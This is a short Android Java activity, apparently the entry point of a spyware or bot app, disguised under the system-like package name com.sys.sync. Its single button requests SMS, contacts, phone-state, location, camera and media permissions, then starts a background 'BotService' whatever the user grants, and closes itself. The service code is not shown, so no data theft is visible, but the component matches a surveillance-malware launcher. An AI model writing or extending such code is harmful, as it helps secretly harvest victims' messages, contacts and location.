package com.sys.sync;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.widget.Button;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Button btn = new Button(this);
        btn.setText("Grant Permissions & Start");
        setContentView(btn);

        btn.setOnClickListener(v -> {
            requestPerms();
        });
    }

    private void requestPerms() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.POST_NOTIFICATIONS);
        perms.add(Manifest.permission.READ_PHONE_STATE);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        perms.add(Manifest.permission.CAMERA);

        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.READ_MEDIA_IMAGES);
        }

        String[] arr = perms.toArray(new String[0]);
        requestPermissions(arr, 100);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        startService(new Intent(this, BotService.class));
        Toast.makeText(this, "Service Started", Toast.LENGTH_SHORT).show();
        finish();
    }
}
